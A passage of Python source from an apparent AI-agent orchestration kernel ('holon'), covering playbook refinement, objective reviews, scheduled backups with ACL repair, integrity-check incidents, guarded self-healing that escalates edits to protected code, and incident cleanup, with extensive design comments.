    def _unwritten_class_playbooks(self) -> list[tuple[str, str, int]]:
        out = []
        for dept_id, task_class, n in self.wconn.execute(
                "SELECT w.dept_id, w.task_class, count(DISTINCT w.id) FROM outputs o JOIN tasks s ON s.id=o.task_id "
                "JOIN tasks w ON w.id=s.parent_id WHERE o.kind='execute' AND o.verified=1 AND w.dept_id IS NOT NULL "
                "AND w.task_class IS NOT NULL AND w.task_class NOT IN ('objective','playbook-refinement','incident',"
                "'retro') AND w.playbook IS NULL GROUP BY w.dept_id, w.task_class HAVING count(DISTINCT w.id)>=?",
                (int(self.config["playbooks"]["class_after"]),)).fetchall():
            slug = self._dept_slug(dept_id)
            if not playbooks.read(self.skills, slug, playbooks.for_class(task_class)) and not self.wconn.execute(
                    "SELECT 1 FROM tasks WHERE stage IS NULL AND title=?",
                    (f"Write playbook: {playbooks.for_class(task_class)}",)).fetchone():
                out.append((slug, task_class, n))
        return out

    def _refinement(self, title: str, name: str, slug: str, pb: dict | None, ev: dict, why: list[str]) -> dict:
        if pb:
            crit = "\n".join(f"- {x['criterion']}: mean p={x['mean']:.2f} over {x['n']} ({x['passed']} passed)"
                             for x in ev["criteria"]) or "- (no judgments yet)"
            fails = "\n".join(f"- {f['work']}: {f['note'][:400]}" for f in ev["verify_fails"][:5]) or "- none"
            learned = "\n".join(f"- {x[:400]}" for x in ev["learned"][-12:]) or "- none recorded"
            vnotes = "\n".join(f"- {x[:600]}" for x in ev["verifier_notes"][-6:]) or "- none"
            gold = (f"{ev['gold']['work_id']}: {(ev['gold']['summary'] or '')[:600]}" if ev.get("gold") else "none yet")
            body = (f"The playbook `{name}` (v{pb['version']}) needs refining: {'; '.join(why)}.\n\n"
                    f"Runs on v{pb['version']}: {ev['runs']} ({ev['done']} done, {ev['failed']} failed).\n\n"
                    f"Rubric judgments per criterion:\n{crit}\n\nVerifier failures:\n{fails}\n\n"
                    f"What the runs learned and proposed (executors):\n{learned}\n\n"
                    f"What verifiers checked (their notes, passes included):\n{vnotes}\n\n"
                    f"Gold standard (the last verified result): {gold}\n\n"
                    f"Current protocol (`holon skill show {name} --dept {slug}`):\n\n{pb['protocol'][:3000]}\n\n"
                    f"Current rubric:\n" + "\n".join(f"- {c}" for c in pb["rubric"]))
        else:
            body = (f"Task class `{ev['task_class']}` has {ev['verified']} verified results in this department and no "
                    f"playbook. Distil one from them (their results and verifier notes: `holon task list --dept "
                    f"{slug}`): the objective, the protocol that worked, and a rubric of checkable criteria.")
        intent = (body + f"\n\nPlan the change as writes to `skill:{name}/SKILL.md` and `skill:{name}/rubric.md` "
                  "(a playbook skill: frontmatter `kind: playbook`, sections `## Objective`, `## Protocol`, "
                  "`## Lessons`; rubric lines start with `- `). Tie every change to the evidence. Sharpen criteria "
                  "that pass when they should not; retire ones that measure nothing; add what verifiers keep "
                  "catching. The kernel bumps the version when the change is verified, and later runs are judged "
                  "against it, so the next refinement can see whether this one helped.")
        w = self.work.add_work(title, intent[:20000], dept=slug, source="kernel", requested_by="kernel", priority=2,
                               task_class="playbook-refinement",
                               acceptance=f"skill:{name} is updated, `holon skill check --dept {slug}` is clean, and "
                                          "each change cites the evidence it answers")
        return {"refinement": w["id"], "playbook": name, "why": why}

    # ── the objective loop: a pool of work and operations steered toward key results ──
    def add_objective(self, title: str, intent: str, *, dept: str, key_results: list[str],
                      project_ref: str | None = None, workdir: str | None = None) -> dict:
        """An objective: its planner decomposes it into one-off work and operations; it stays open while its
        pool runs, and its review reshapes the pool until the key results are met."""
        if not key_results:
            raise ValueError("an objective needs at least one key result (--key-result)")
        return self.work.add_work(title, intent, dept=dept, task_class="objective", project_ref=project_ref,
                                  acceptance="\n".join(f"- {k}" for k in key_results), workdir=workdir,
                                  source=CHAIR if self.actor == CHAIR else "agent", requested_by=self.actor,
                                  priority=1)

    def objective_dashboard(self, oid: str) -> str:
        o = self.work.get(oid)
        kids = [dict(r) for r in self.wconn.execute(
            "SELECT * FROM tasks WHERE stage IS NULL AND objective_id=? AND requested_by NOT LIKE 'recurring:%' "
            "ORDER BY created_at", (oid,))]
        lines = [f"**{o['title']}** [{o['status']}]", "", "Key results:", o["acceptance"] or "(none)", "", "Work:"]
        lines += [f"- {k['title']} [{k['status']}, {k['lane']}]" for k in kids if k["task_class"] != "objective"] or ["- none"]
        lines += ["", "Operations:"]
        for r in self.operations():
            src = self.work.get(self.work.get(r["plan"])["parent_id"])
            if src["objective_id"] != oid:
                continue
            body = (self.work.output(r["plan"]) or {"body": {}})["body"]
            pb = playbooks.read(self.skills, self._dept_slug(src["dept_id"]), body.get("playbook") or "")
            crit = self.wconn.execute("SELECT criterion, avg(p), count(*) FROM judgments WHERE playbook=? AND version=? "
                                      "GROUP BY criterion", (pb["name"], pb["version"])).fetchall() if pb else []
            lines.append(f"- {r['title']} ({r['lane']}, `{r['cron']}`, {'on' if r['enabled'] else 'off'}): fired "
                         f"{r['fired']}, done {r['done']}, failed {r['failed']}"
                         + (f"; playbook v{pb['version']}" if pb else "")
                         + "".join(f"\n  - {c[0][:90]}: mean p={c[1]:.2f} over {c[2]}" for c in crit))
        done = [k for k in kids if k["status"] == "done"][-5:]
        if done:
            lines += ["", "Latest results:"]
            for k in done:
                ex = self.work.last_execute_output(k["id"])
                lines.append(f"- {k['title']}: {((ex or {}).get('summary') or '')[:200]}")
        return "\n".join(lines)

    def _objective_reviews(self) -> list[dict]:
        """An objective's review is due when its pool has finished a cycle (nothing of its own in flight and
        something finished since the last review) or every `review_every_days`."""
        out = []
        every = timedelta(days=float(self.config["objectives"]["review_every_days"]))
        for o in self.wconn.execute("SELECT * FROM tasks WHERE stage IS NULL AND task_class='objective' AND "
                                    "status='waiting'").fetchall():
            o = dict(o)
            if any(s["stage"] == "retro" and s["status"] in ("ready", "claimed") for s in self.work.stages(o["id"])):
                continue
            last = max([s["created_at"] for s in self.work.stages(o["id"], "retro")] or [o["updated_at"]])
            busy = self.wconn.execute(
                "SELECT 1 FROM tasks WHERE stage IS NULL AND objective_id=? AND requested_by NOT LIKE 'recurring:%' "
                "AND status NOT IN ('done','failed','cancelled')", (o["id"],)).fetchone()
            moved = self.wconn.execute(
                "SELECT 1 FROM tasks WHERE stage IS NULL AND objective_id=? AND status IN ('done','failed','cancelled') "
                "AND updated_at>?", (o["id"], last)).fetchone()
            stale = last < (datetime.now(timezone.utc) - every).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
            if (moved and not busy) or (stale and moved):
                with write_txn(self.wconn):
                    r = self.work.add_retro(o["id"], "objective review: " + (
                        "its pool finished a cycle" if not busy else f"{every.days} days since the last review"))
                if r:
                    out.append({"objective_review": r["id"], "objective": o["id"]})
        return out

    def _backup(self) -> list[dict]:
        """Every `backup_every_h`, a consistent copy of the instance (the organization exists nowhere else);
        a failure opens an incident. The older backups past `[retention] backup_keep` are then pruned and
        reported: a backup that fills the disk it protects is worthless."""
        h = self.config["healing"]
        last = self._setting("backup_ts")
        if not h["backup_every_h"] or (last and last > (datetime.now(timezone.utc) - timedelta(
                hours=float(h["backup_every_h"]))).strftime("%Y-%m-%dT%H:%M:%S.%fZ")):
            return []
        from holon.integrity import backup
        dest = h["backup_to"] or str(self.home.root / "backups")
        try:
            # THE REPAIR RUNS WHEN THE BACKUP NEEDS IT, not once at apply time.
            #
            # Measured 2026-11-12: the isolation apply repaired the harness's state store, and
            # the next backup read every file. The one after that denied a read again -- on a
            # file the agent had created SINCE the apply, whose mask was `---` again. The
            # harness creates its session files 0700, and a chmod 0700 on a file carrying a
            # POSIX ACL rewrites that ACL's MASK, so every named entry on it reads
            # `#effective:---` and the operator cannot read it. The default ACL cannot prevent
            # it: the default governs what the file INHERITS, and the chmod comes after.
            #
            # So the repair is repeated, as the agent, immediately before the copy. The
            # backup is the thing that needs the read, so the backup is the thing that asks.
            #
            # **AND IT IS ASKED ONCE.** `backup.backup()` is what asks -- it is the copy, and
            # the copy is what needs the read -- so this function does not ask again. It used
            # to, and the repair is not cheap: measured 2026-11-13, `setup_plan` alone is
            # 0.36 s for 696 ACL commands and 67 agent repairs, and every backup paid it
            # twice.
            took = [{"backup": backup.backup(self, dest)["path"]}]
            # THE STAMP GOES DOWN AFTER THE COPY, NOT BEFORE IT. It used to be written in its own
            # transaction above, so a copy that failed -- disk, permissions, `shutil.Error` --
            # left the stamp advanced and the gate at the top of this method suppressed every
            # retry for `backup_every_h` (24 h by default). The incident was opened, so the
            # operator heard, and the next attempt was a day away: on the one copy of the
            # organisation that exists nowhere else. `_keys_gc` and `_lint_health` both stamp
            # after the work; this was the odd one out.
            #
            # The doctor's `backup.stale` check reads the newest COMPLETE manifest rather than
            # this stamp, which is a real compensation -- but it is a reader working around a
            # writer that recorded the wrong fact, and the stamp is what gates the retry.
            with write_txn(self.wconn):
                self.wconn.execute("INSERT OR REPLACE INTO settings VALUES ('backup_ts', ?)",
                                   (now(),))
            took.extend({"backup_pruned": f"{r['bytes'] / 1048576:.0f} MB in {Path(r['path']).name}"}
                        for r in backup.prune(dest, int(self.config["retention"]["backup_keep"])))
            # **WHAT THE PRUNE CANNOT SEE IS PART OF THE PRUNE'S ANSWER.** The retention record
            # said what it removed and nothing about what it never looked at. Measured 2026-11-16:
            # 583 MB of the live instance's 1.3 GB `backups/` sat in five operator-named
            # directories the `holon-backup-*` glob does not match, so a clean prune line was
            # printed while nearly half the disk was unaccounted for. They are deliberate
            # snapshots and `unmanaged()` never removes them; the record now says they exist and
            # how large they are, so the operator can decide rather than discover it by disk.
            _unmanaged = backup.unmanaged(dest)
            if _unmanaged:
                took.append({"backup_unmanaged": (
                    f"{sum(r['bytes'] for r in _unmanaged) / 1048576:.0f} MB in "
                    f"{len(_unmanaged)} entr"
                    f"{'y' if len(_unmanaged) == 1 else 'ies'} carried by no retention rule: "
                    + ", ".join(Path(r["path"]).name for r in _unmanaged))})
            return took
        except Exception as e:
            # NOT JUST `OSError`. `shutil.copytree` raises `shutil.Error` when it cannot copy
            # some of a tree's files, and `shutil.Error` is not an `OSError` -- so a copy that
            # died on a dangling symlink escaped this handler entirely: no incident, and (before
            # the backup learned to record a partial copy) no manifest either. Measured live
            # 2026-11-12: the daily backup had been incomplete for THIRTEEN days and every guard
            # read green, because the only copy of the organization was failing silently.
            r = self._incident("Incident: the scheduled backup failed", f"`holon backup` failed: {e}\nFix the "
                               "cause (disk, permissions, `[healing] backup_to`); done when the next backup succeeds.")
            return [r] if r else []

    def _repair_agent_state(self) -> list[str]:
        """Re-state the agent's OWN ACLs, as the agent, so the operator can read its state.

        Only the owner of a file may set its ACL, so this has to run AS THE AGENT -- which is
        what the isolation runner is: it runs as the agent by construction, and the kernel
        (running as the operator) is one of its allowed callers.

        The repair is idempotent and it is cheap: one `setfacl -R -m u:<owner>:rX,m::rwx`
        per write target, through the runner's socket. It is needed before EVERY backup,
        because the harness creates files after the last one.
        """
        from holon.execution import isolation as iso
        try:
            plan = iso.setup_plan(self)
        except Exception:
            return []
        addr = plan.get("runner_addr")
        if not addr:
            return []
        done = []
        for cmd in plan.get("agent_repairs") or []:
            res = iso.runner_exec(" ".join(cmd), str(cmd[-1]), addr, timeout_s=900)
            if not res["exit_code"]:
                done.append(cmd[-1])
        return done

    _DOCTOR_COMMAND_PAREN = re.compile(r"\([^)]*`[^`]*?\s[^`]*?`[^)]*\)")
    _DOCTOR_GIT_COMMAND = re.compile(r"`git[^`]*`")

    def _doctor_incident_intent(self, check: str, msgs: list[str]) -> str:
        """The doctor incident, as the Chair reads it over a phone.

        `holon doctor`'s findings are written for an operator at a terminal: they name the working
        tree by host path and tell the reader to run a shell command. Neither is actionable from a
        phone, and the incident's stored text is what the digest and `task show` read — so the
        intent carries what the Chair needs: what is wrong (absolute host paths mapped onto the
        instance's own name), what it means (the fault is live and unattended), and what to run
        (`holon doctor`, the re-check that closes this incident). A backticked command that names a
        step — `git status --porcelain`, the one offender — is dropped, never shown mid-sentence; a
        bare `git` command outside backticks is left alone rather than guessed at. The raw finding
        text is reproducible with `holon doctor` and is deliberately not stored in the incident
        row. The incident's TITLE is unchanged on purpose: `_resolve_incidents` and `incident_key`
        are keyed on it, so changing the wording here would open a second incident per cause.
        """
        # lazy: cli loads the registry; the heartbeat does not want that on every tick
        from holon.cli import _instance_relative
        findings = " ".join(_instance_relative(str(m)) for m in msgs[:10])
        findings = self._DOCTOR_COMMAND_PAREN.sub("", findings)  # "(`git status --porcelain` names them)"
        findings = self._DOCTOR_GIT_COMMAND.sub("", findings)
        findings = re.sub(r"\(\s*\)", "", findings)
        findings = re.sub(r"\s{2,}", " ", findings)
        findings = findings.strip(" .—-")
        return (f"`holon doctor` reports a fault: {findings}\n\n"
                f"What this means: the fault is live and unattended — the next tick repeats it until it is fixed.\n"
                f"What to run: `holon doctor` — this incident is done when the `{check}` check reports clean.")

    def watchdog(self) -> dict:
        """N-1's watchdog half: an OUT-OF-TICK check that the clock is alive, opening an incident
        when it is not — callable by a timer that runs independently of `holon tick`.

        THE GAP THIS CLOSES (Hydrogen B-1). `heartbeat.stale` and `_doctor` both run INSIDE the
        tick; the one instrument that could name a dead clock was the clock, so a `holon tick` that
        is wedged or crash-looping (the 2026-11-23 live outage, and the 568-minute silence of
        2026-10-31) reaches nobody. A watchdog that runs on its OWN timer — a separate systemd unit
        that does not share the tick's fate — reads the same stamp and, if it is stale, opens the
        incident directly. Fail-safe by construction: when the tick is healthy the stamp is fresh
        and the watchdog is silent; when the tick is dead the watchdog is exactly what survives to
        say so. It reuses `doctor.heartbeat_age_minutes` so it can never disagree with the doctor
        about what "stale" means (one rule, not a copy).
        """
        from holon.integrity import doctor
        state, age = doctor.heartbeat_age_minutes(self)
        if state == "fresh":
            return {"heartbeat": "fresh", "age_min": int(age or 0)}
        if state == "absent":
            # A young instance that has never ticked is not a fault; the doctor treats it the same.
            return {"heartbeat": "absent"}
        # stale or unreadable: open the incident the dead clock could not open for itself. `_incident`
        # de-dupes by title, so a watchdog that fires every few minutes leaves ONE incident, not one
        # per tick -- the same promise `_doctor` makes.
        title = "Incident: the heartbeat has stopped"
        if state == "unreadable":
            intent = ("The out-of-tick watchdog read `.clock/last_tick` and could not parse it: the "
                      "heartbeat's liveness stamp should hold one integer, the unix seconds of the last "
                      "successful tick. The clock (`holon tick`) is not proving it is alive. Restart it "
                      "and read the tick's errors in the journal / the gateway's log.")
        else:
            intent = (f"The out-of-tick watchdog read `.clock/last_tick` and it is {int(age or 0)} minutes "
                      "old (the tick runs every 2 minutes): the heartbeat has stopped, so due operations "
                      "never fire and expired leases never renew. This incident was opened from OUTSIDE the "
                      "tick precisely because the tick is what died -- the in-tick `heartbeat.stale` check "
                      "could not run to raise it. Restart `holon tick` and read its errors in the journal / "
                      "the gateway's log.")
        r = self._incident(title, intent)
        return {"heartbeat": state, "age_min": int(age) if age is not None else None, "incident": r}

    def _doctor(self) -> list[dict]:
        """Integrity on the heartbeat: every `doctor_every_min`, run `holon doctor`; each failing check opens
        an incident (one per check until it is resolved), which the Chair is told about."""
        every = int(self.config["healing"]["doctor_every_min"])
        last = self._setting("doctor_ts")
        if not every or (last and last > (datetime.now(timezone.utc) - timedelta(minutes=every))
                         .strftime("%Y-%m-%dT%H:%M:%S.%fZ")):
            return []
        from holon.integrity import doctor, heal
        findings = doctor.run(self)
        # A QUEUE NOBODY CAN DRAIN IS A FINDING, NOT A BUSY BOARD. Repair stages routed
        # to a department with no `repair`-capable employee stayed `ready` forever and
        # nothing said why; this makes the starvation visible on the same sweep that
        # would otherwise report a clean board.
        findings.extend(self._queue_starvation_findings())
        # THE HEAL PASS RUNS BEFORE THE INCIDENTS ARE OPENED. An `auto` repair removes its cause in
        # the same sweep that found it, so the finding never becomes a page and the old incident
        # for it closes on this run (`_resolve_incidents`) instead of waiting for a Chair to read
        # a fault the kernel already fixed. The agent-class work is opened beside the incident on
        # purpose: the incident is the Chair's ledger of the cause, the repair is the body's act
        # on it, and `_resolve_incidents` closes the first when the check reads clean.
        healed = self._heal(findings)
        healed_keys = {h["key"] for h in healed if h.get("healed")}
        if healed_keys:
            findings = [f for f in findings if heal.key(f) not in healed_keys]
        errors: dict[str, list[str]] = {}
        for f in findings:
            if f["severity"] == "error":
                errors.setdefault(f["check"], []).append(f["message"])
        # ONE TRANSACTION FOR THE WHOLE SWEEP, not just the timestamp. `_incident` is
        # read-then-insert, and its atomicity comes from `write_txn`; this loop used to write the
        # timestamp in one transaction and then call `_incident` OUTSIDE it, per check. So the
        # doctor's path and the trigger sweep could both read "no open incident" for the same check
        # and both insert. MEASURED LIVE 2026-11-24: every `isolation.broker_stale` occurrence
        # produced EXACTLY TWO incidents, 10 ms apart, one plain and one `research: `-prefixed --
        # same `incident_key`, same `source='kernel'`, same department. Eight pairs in six hours,
        # twenty-four hours of pairs before that. The prefix is a routing label, so the dedupe key
        # was right and the TRANSACTION was too narrow.
        out = []
        with write_txn(self.wconn):
            self.wconn.execute("INSERT OR REPLACE INTO settings VALUES ('doctor_ts', ?)", (now(),))
            for check, msgs in errors.items():
                r = self._incident(f"Incident: doctor reports {check}",
                                   self._doctor_incident_intent(check, msgs))
                if r:
                    out.append(r)
        out.extend(self._resolve_incidents(set(errors)))
        out.extend(self._waive_unguarded_closes())
        out.extend(healed)
        return out

    def _heal(self, findings: list[dict]) -> list[dict]:
        """Turn findings into the smallest act that removes them (the plan is `integrity.heal`).

        THE THREE VERDICTS, and why the split is the design rather than a detail: an `auto` fix is
        a rewrite of something the kernel owns and can prove is stale (a recorded root that no
        longer names the tree it is running from); an `agent` fix is real work on a file the kernel
        does NOT own (a unit, a cron line, a script, a permission); a `chair` fix is a decision.

        AN AGENT FIX IS ROUTED TO A DEPARTMENT THAT CAN PERFORM ONE. Measured live 2026-11-23:
        23 `repair` stages sat `ready` and unclaimable in `executive`, the one department whose
        profile has no filled `steward` slot -- because the incidents they escalated from inherited
        `[healing] incident_dept`. Nothing refused, because a name that resolves is not a target
        that works. So the department is CHOSEN by reach, and when nothing in the estate can repair
        the work still opens with the missing hire named in its own intent.

        Dedupe is on the FINDING (`heal.key`), not on the title: one live repair per cause, however
        often the sweep runs, and the marker is matched with its wildcards escaped.
        """
        out: list[dict] = []
        from holon.integrity import cordon, heal
        dist = Path(__file__).resolve().parents[2]
        roots: list[Path] = []
        for r in (self.home.root, dist, dist.parent, dist.parents[1]):
            if r not in roots:
                roots.append(r)
        autoheal = bool((self.config.get("healing") or {}).get("autoheal", True))
        for act in heal.plan(findings, roots):
            try:
                if act["kind"] == "auto":
                    if not autoheal:
                        continue
                    check = act.get("check") or ""
                    # AN AUTO RULE THAT INFERS MUST EARN ITS WRITE. A deterministic rewrite (the
                    # recorded root disagreeing with the running tree) applies on the first sweep,
                    # because its answer is a fact. A rule that GUESSES -- this shape of finding
                    # usually means that change -- is measured in shadow first and may not mutate
                    # live state until it has won its window. The loss of a shadow play is itself
                    # the evidence: a rule whose own dry run cannot name a change is not a rule.
                    if not heal.is_deterministic_auto(check):
                        st = self._shadow_note(check, bool(self._heal_auto(act, apply=False)))
                        if st["state"] != "promoted":
                            out.append({"heal": check, "key": act["key"], "shadowed": True,
                                        "wins": st["wins"], "plays": st["plays"],
                                        "verdict": st["state"],
                                        "why": "an auto rule that infers a change must win its "
                                               "shadow window before it may mutate live state"})
                            continue
                    got = self._heal_auto(act)
                    if got:
                        out.append({**got, "key": act["key"]})
                elif act["kind"] == "agent":
                    # THE CORDON RUNS BEFORE THE BODY IS BOUGHT. An unattended repair that names
                    # the kernel core, an integrity check, or a test suite is a self-modification:
                    # the estate would be rewriting its own rules with nobody reading. The finding
                    # is NOT healed and not turned into work -- the incident stays open for the
                    # Chair, which is the act a protected path needs (`heal.classify`'s `chair`).
                    guard = cordon.evaluate_act(act, dist)
                    if not guard["ok"]:
                        out.append({"heal": act.get("check"), "key": act["key"],
                                    "cordoned": guard["cordoned"], "escalated": "chair",
                                    "why": "an unattended repair may not edit the kernel core, an "
                                           "integrity check, or a test suite"})
                        continue
                    got = self._heal_agent(act)
                    if got:
                        out.append(got)
            except Exception as e:      # one act that raises must not stop the others
                out.append({"heal": act.get("check"), "key": act["key"],
                            "error": f"{type(e).__name__}: {e}"})
        return out

    # A2: the record itself lives in `integrity.shadow` now -- one owner for the state machine
    # and its `settings` row. These two names remain because the kernel's sweep and the guard
    # class read them, and a delegation is cheaper than a second copy of the transition rules.
    def _shadow_read(self, check: str) -> dict:
        from holon.integrity import shadow
        return shadow.read(self.wconn, check)

    def _shadow_note(self, check: str, won: bool) -> dict:
        from holon.integrity import shadow
        return shadow.note(self.wconn, check, won)

    def _heal_auto(self, act: dict, *, apply: bool = True) -> dict | None:
        """The kernel's own record, rewritten only where the repair is a fact.

        `code.root` is the whole set today, and it is the right shape for the set: the setting
        records which checkout migrated this instance, the process is RUNNING from one, and a
        disagreement is by definition a stale record -- there is nothing to judge and no way for
        the rewrite to be wrong. Every other auto candidate (a schedule's command, a unit's path)
        needs a body, because the kernel does not own the file or the row's meaning.
        """
        if act.get("check") == "code.root":
            running = str(Path(__file__).resolve().parents[2])
            if not apply:
                # the dry run a shadow play is judged on: the same derivation, no write
                return {"heal": "code.root", "would_heal": True, "recorded_root": running}
            with write_txn(self.wconn):
                self.wconn.execute("INSERT OR REPLACE INTO settings VALUES ('code_root', ?)",
                                   (running,))
            return {"heal": "code.root", "healed": True, "recorded_root": running}
        return None

    def _heal_agent(self, act: dict) -> dict | None:
        """Open the repair work a body can do, once per cause, in a department that can do it."""
        dept, why = self._heal_dept()
        marker = f"heal key: {act['key']}"
        live = ("blocked", "open", "waiting", "needs_input", "ready")
        pending = self.wconn.execute(
            "SELECT 1 FROM tasks WHERE stage IS NULL AND task_class='repair' "
            "AND status IN (?, ?, ?, ?, ?) AND intent LIKE ? ESCAPE '\\'",
            [*live, f"%{self._like_literal(marker)}%"]).fetchone()
        if pending:
            return None
        subject = act.get("subject") or ""
        title = f"Heal: {act.get('check')} {Path(subject).name}".strip()[:120]
        with write_txn(self.wconn):
            w = self.work._add_work(
                title,
                f"A system-integrity finding that a body can repair -- the kernel found it and "
                f"cannot act on it, because the thing to rewrite is not the kernel's to own.\n"
                f"{marker}\n"
                f"FINDING: {subject} {act.get('path') or ''}\n"
                f"FIX: {act.get('fix') or 'find the live target, or retire the reference'}\n"
                f"{why}\n"
                "Done when the finding is gone AND whatever it broke works again; the next "
                "doctor sweep is the read-back, so do not close this on an intention.",
                dept=dept, source="kernel", requested_by="kernel", task_class="repair", expand=False)
            self.work._add_stage(w, "repair", [])
        return {"heal": act.get("check"), "repair": w["id"], "dept": dept,
                "replacement": act.get("replacement")}

    def _queue_starvation_findings(self) -> list[dict]:
        """Ready repair stages in departments where no person's roles reach `repair`.

        The mechanism is the one `_heal_dept` already uses to ROUTE such work: roles are
        read per person, not per unfilled slot. A department holding repair stages with
        an empty reach is the 2026-11-23 defect (23 unclaimable repairs in `executive`)
        recurring, and it must page rather than wait for an operator to notice.
        """
        out: list[dict] = []
        for d in self.org.depts():
            waiting = self.wconn.execute(
                "SELECT count(*) FROM tasks WHERE stage='repair' AND status IN ('ready','claimed') "
                "AND dept_id=?", (d["id"],)).fetchone()[0]
            if not waiting:
                continue
            reach: set[str] = set()
            try:
                people = self.org.employees(d["id"])
            except Exception:
                people = []
            for e in people:
                for role in e.get("roles") or []:
                    reach |= set(vocab.ROLE_STAGES.get(role, ()))
            if "repair" not in reach:
                out.append({
                    "check": "queue.repair_unclaimable", "severity": "error",
                    "subject": d["slug"],
                    "message": (f"{waiting} repair stage(s) wait in {d['slug']}, where no active "
                                f"employee's roles reach `repair`: the queue cannot be claimed. "
                                f"Hire or reassign a role that performs repair in that department.")})
        return out

    def _heal_dept(self) -> tuple[str, str]:
        """Where a repair can actually land: the first department whose FILLED slots reach
        `repair`, preferring the configured incident department, then the least loaded.

        Returns the department and the sentence the work carries when the preference had to be
        overridden -- the refusal is explained, which is the estate's own rule for every gate.
        """
        prefer = (self.config.get("healing") or {}).get("incident_dept") or ""
        capable: list[tuple[str, int]] = []
        for d in self.org.depts():
            # EACH PERSON'S OWN ROLES, not an unfilled slot's declaration. `staffing()` answers
            # "is this profile whole" -- a slot is `ok` only when ONE person holds all of its
            # roles -- and that is the wrong question here: a department with a steward and no
            # lead could still perform the repair, and a department whose slot is merely declared
            # could not. Reach is what the people can do today.
            try:
                people = self.org.employees(d["id"])
            except Exception:
                continue
            reach: set[str] = set()
            for e in people:
                for role in e.get("roles") or []:
                    reach |= set(vocab.ROLE_STAGES.get(role, ()))
            if "repair" not in reach:
                continue
            load = self.wconn.execute(
                "SELECT count(*) FROM tasks WHERE stage='repair' AND status IN ('ready','claimed') "
                "AND dept_id=?", (d["id"],)).fetchone()[0]
            capable.append((d["slug"], load))
        if prefer and any(s == prefer for s, _ in capable):
            return prefer, ""
        if capable:
            slug, _ = min(capable, key=lambda t: (t[1], t[0]))
            why = ""
            if prefer:
                why = (f"ROUTED TO {slug}: `[healing] incident_dept` names {prefer}, which has no "
                       f"filled `steward` slot, so a repair there would be unclaimable.")
            return slug, why
        return EXECUTIVE, (
            "NOBODY IN THE ESTATE CAN PERFORM 'repair': no active department has a filled "
            "`steward` slot. This stage will wait until one is hired (`holon hr hire` / "
            "`holon hr reassign --roles steward`).")

    def _resolve_incidents(self, failing: set[str]) -> list[dict]:
        """Close a doctor incident whose check is clean again — the promise `_doctor` makes in its
        own text ("the incident is done when doctor is clean for this check") that nothing kept.

        Measured 2026-10-30 on the live instance: **4 of 7** open incidents named checks that now
        report clean, `isolation.off` among them — a boundary that had been closed was still on
        the Chair's board as an open incident. The board lied in the direction that costs work: an
        incident someone has already made obsolete stays open, so nobody reads it, and the next
        real one arrives beside a pile of closed-but-open ones.

        Two rules, both measured rather than assumed. It closes only work THIS mechanism opened
        (title and `source='kernel'`), so an incident the Chair wrote by hand — which may name
        something no check covers at all — is not the kernel's to retire. And it goes through
        `Work._set`, so the close is hash-chained like every other status change (law 4): who
        closed it and when survives in the audit trail instead of only in the row."""
        out = []
        with write_txn(self.wconn):
            rows = self.wconn.execute(
                "SELECT id, title FROM tasks WHERE stage IS NULL AND source='kernel' AND "
                "title LIKE 'Incident: doctor reports %' AND status IN "
                "('open','blocked','waiting','needs_input')").fetchall()
            for row in rows:
                check = row["title"][len("Incident: doctor reports "):]
                if check in failing:
                    continue
                # `actor="kernel"` is load-bearing. Without it `Work._set` falls back to
                # `_event`'s default, which is `self.actor` -- and the heartbeat's Kernel is
                # constructed with `actor=chair`, so every close the sweep made was recorded in
                # the hash-chained trail as **the Chair's own act**. Measured live 2026-11-04:
                # 7 closed doctor incidents, every one of them `by chair`, carrying this
                # method's own note text ("doctor reports X clean again") and interleaved with
                # `by kernel` notify rows from the same heartbeat. An operator reading the
                # trail cannot tell the kernel closing its own incident from the Chair
                # reviewing it, and the audit trail is the one place that difference is
                # evidence rather than inference.
                self.work._finish(self.work.get(row["id"]), "done", f"doctor reports {check} clean again",
                                  actor="kernel")
                # K-2 (G3, 2026-10-30): this close is the kernel's own, so it must leave the
                # board something that re-checks it -- a registered guard, or a recorded
                # waiver that says why there is none. Without one, doctor's `incident.guard`
                # warns on every close the sweep performs (measured live: 5 `done` incidents,
                # 0 guards, so every automated close produced a warning the Chair must clear
                # by hand, and a warning nobody can clear from a command is one they stop
                # reading). A guard names a `[checks.class]` entry the Chair authored, and
                # the kernel must not invent one; but for a DOCTOR incident the re-check
                # genuinely exists -- the check that just reported clean. So the sweep
                # registers the doctor check itself, by name, and `_guard_triggers` runs it
                # on the heartbeat exactly as it runs a Chair's check: a failure reopens
                # the incident, which is the promise K-2 always made.
                guard = self._doctor_guard_exists(check)
                if guard is not None:
                    self.wconn.execute("INSERT OR REPLACE INTO guards VALUES (?,?,?,?,?)",
                                       (row["id"], f"doctor reports {check}", guard, 300, now()))
                    self.work._event("work", row["id"], None, None,
                                     f"guard registered: doctor reports {check} ({guard})")
                else:
                    # No check class is declared for this check. Record the waiver rather than
                    # leaving the warning: the sweep owns this close, so it must say why the
                    # close carries no guard, in the settings key doctor.read and the Chair's
                    # `incident waive` both read. `_put_raw` because the sweep is already inside
                    # `write_txn`, and `_put` opens its own -- "cannot start a transaction within
                    # a transaction" is how the first draft of this fix was caught.
                    self.auth._put_raw(f"incident:{row['id']}:waived",
                                       f"the doctor check `{check}` has no `[checks.class]` entry, "
                                       f"so no command-decidable guard can be registered for it; "
                                       f"`holon doctor` itself is the re-check, and this close was "
                                       f"made by the kernel's incident sweep on seeing it clean"[:400])
                out.append({"incident": row["id"], "title": row["title"], "closed": True})
        out.extend(self._resolve_run_failure_incidents())
        return out

    def _resolve_run_failure_incidents(self) -> list[dict]:
        """Close `Incident: runs keep failing on <task>` once that task is TERMINAL.

        MEASURED LIVE 2026-11-23: 163 open incidents on the Chair's board, and **91 of the 93**
        `runs keep failing` ones named a task that had since reached `failed`. The work is over --
        there is no run left to fail -- and the incident stayed open forever.

        `_resolve_incidents` above closes the doctor family, and its own docstring says why this
        matters: "an incident someone has already made obsolete stays open, so nobody reads it, and
        the next real one arrives beside a pile of closed-but-open ones." That reasoning covers this
        family exactly; the sweep simply never reached it. The incident generator keys a row per
        stuck task, so one bad afternoon leaves a hundred permanent entries.

        A guard is NOT registered here, and that is deliberate rather than an oversight: a doctor
        incident is re-checked by the doctor check that just went clean, but a run-failure incident
        is re-checked by the task itself -- when the task is terminal there is no live condition to
        guard, and registering a guard for one would fire forever on a closed work. So the waiver is
        recorded instead, which is the same escape `_resolve_incidents` uses for a check with no
        `[checks.class]` entry.
        """
        out: list[dict] = []
        with write_txn(self.wconn):
            rows = self.wconn.execute(
                "SELECT id, title FROM tasks WHERE stage IS NULL AND source='kernel' AND "
                "title LIKE 'Incident: runs keep failing on %' AND status IN "
